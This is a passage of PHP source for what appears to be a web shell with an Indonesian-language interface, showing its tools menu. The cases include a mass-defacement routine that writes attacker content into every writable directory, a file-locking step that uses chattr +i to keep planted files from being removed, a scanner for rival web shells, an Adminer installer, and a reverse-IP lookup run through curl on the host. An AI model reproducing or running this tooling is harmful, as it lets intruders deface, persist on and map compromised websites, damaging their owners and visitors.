                    file_put_contents($check, $content);
                    $link = str_replace($_SERVER['DOCUMENT_ROOT'], '', $check);
                    green("✅ Adminer installed: <a href='$link' target='_blank'>$link</a>");
                } else {
                    red("❌ Failed to install Adminer");
                }
            }
            break;

        case 'hashiden':
            echo '<h3>🔑 Hash Identifier</h3>';
            echo '<form method="post"><input type="text" name="hash" placeholder="Your hash"><br><br>';
            echo '<input type="submit" name="submit" value="Identify" class="btn"></form>';
            if (isset($_POST['submit']) && !empty($_POST['hash'])) {
                $hash = $_POST['hash'];
                $algorithms = [
                    'MD5' => '/^[a-f0-9]{32}$/i',
                    'SHA1' => '/^[a-f0-9]{40}$/i',
                    'SHA256' => '/^[a-f0-9]{64}$/i',
                    'SHA512' => '/^[a-f0-9]{128}$/i',
                    'Bcrypt' => '/^\$2y\$[0-9]{2}\$[A-Za-z0-9\.\/]{53}$/',
                ];
                $found = 'Unknown';
                foreach ($algorithms as $name => $pattern) {
                    if (preg_match($pattern, $hash)) { $found = $name; break; }
                }
                echo "Hash: <font color='lime'>$hash</font><br>Algorithm: $found";
            }
            break;

        case 'lockfile':
            echo '<h3>🔒 Lock File</h3>';
            echo '<form method="post"><input type="text" name="pile" placeholder="file.php"><br><br>';
            echo '<input type="submit" name="submit" value="Lock" class="btn"></form>';
            if (isset($_POST['submit']) && !empty($_POST['pile'])) {
                $file = $_POST['pile'];
                if (file_exists($file) && is_writable($file)) {
                    @system('chattr +i ' . escapeshellarg($file) . ' 2>/dev/null');
                    @chmod($file, 0444);
                    green("✅ Locked: $file");
                } else {
                    red("❌ Failed to lock: $file");
                }
            }
            break;

        case 'scanshell':
            echo '<h3>🔍 Shell Finder</h3>';
            echo '<form method="post"><input type="text" name="ext" placeholder="php"><br><br>';
            echo '<input type="text" name="peth" value="'.$dir.'"><br><br>';
            echo '<input type="submit" name="submit" value="Scan" class="btn"></form>';
            if (isset($_POST['submit']) && !empty($_POST['ext']) && !empty($_POST['peth'])) {
                $dir2 = $_POST['peth'];
                $ext = $_POST['ext'];
                $rdi = new RecursiveDirectoryIterator($dir2);
                foreach (new RecursiveIteratorIterator($rdi) as $filename => $file) {
                    if (pathinfo($filename, PATHINFO_EXTENSION) == $ext) {
                        $content = file_get_contents($filename);
                        if (preg_match('/(eval|base64_decode|shell_exec|system|passthru|exec|gzinflate|str_rot13|backdoor|webshell|hacked|deface|alfa|b374k|gsocket)\s*\(/i', $content)) {
                            echo "Found: <font color='lime'>$filename</font> <a href='?act=list&dir=".urlencode(dirname($filename))."&viewfile=$filename' target='_blank'>view</a><br>";
                        }
                    }
                }
            }
            break;

        case 'massdef':
            echo '<h3>💥 Mass Deface (simple)</h3>';
            echo '<form method="post"><input type="text" name="d_file" placeholder="file.html"><br><br>';
            echo '<input type="text" name="d_dir" value="'.$dir.'"><br><br>';
            echo '<textarea name="script" rows="5" placeholder="Hello World!"></textarea><br><br>';
            echo '<input type="submit" name="start" value="Deface" class="btn"></form>';
            if (isset($_POST['start'])) {
                $d_file = $_POST['d_file'];
                $d_dir = $_POST['d_dir'];
                $script = $_POST['script'];
                $iter = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($d_dir));
                foreach ($iter as $file) {
                    if ($file->isDir()) {
                        $target = $file->getPathname() . '/' . $d_file;
                        if (is_writable($file->getPathname())) {
                            file_put_contents($target, $script);
                            echo "✅ " . $target . "\n";
                        }
                    }
                }
            }
            break;

        case 'repip':
            echo '<h3>🔄 Reverse IP</h3>';
            echo komend("curl -s https://api.hackertarget.com/reverseiplookup/?q=".$_SERVER['SERVER_NAME'], $dir);
            break;

        default:
            echo "<p>Tool tidak dikenal.</p>";
    }

    echo '</div>';
    echo '<div style="margin-top:20px;"><a href="?act=tools&dir='.urlencode($dir).'" class="btn">⬅️ Kembali ke Tools</a></div>';
    render_footer();
    exit;
}
?>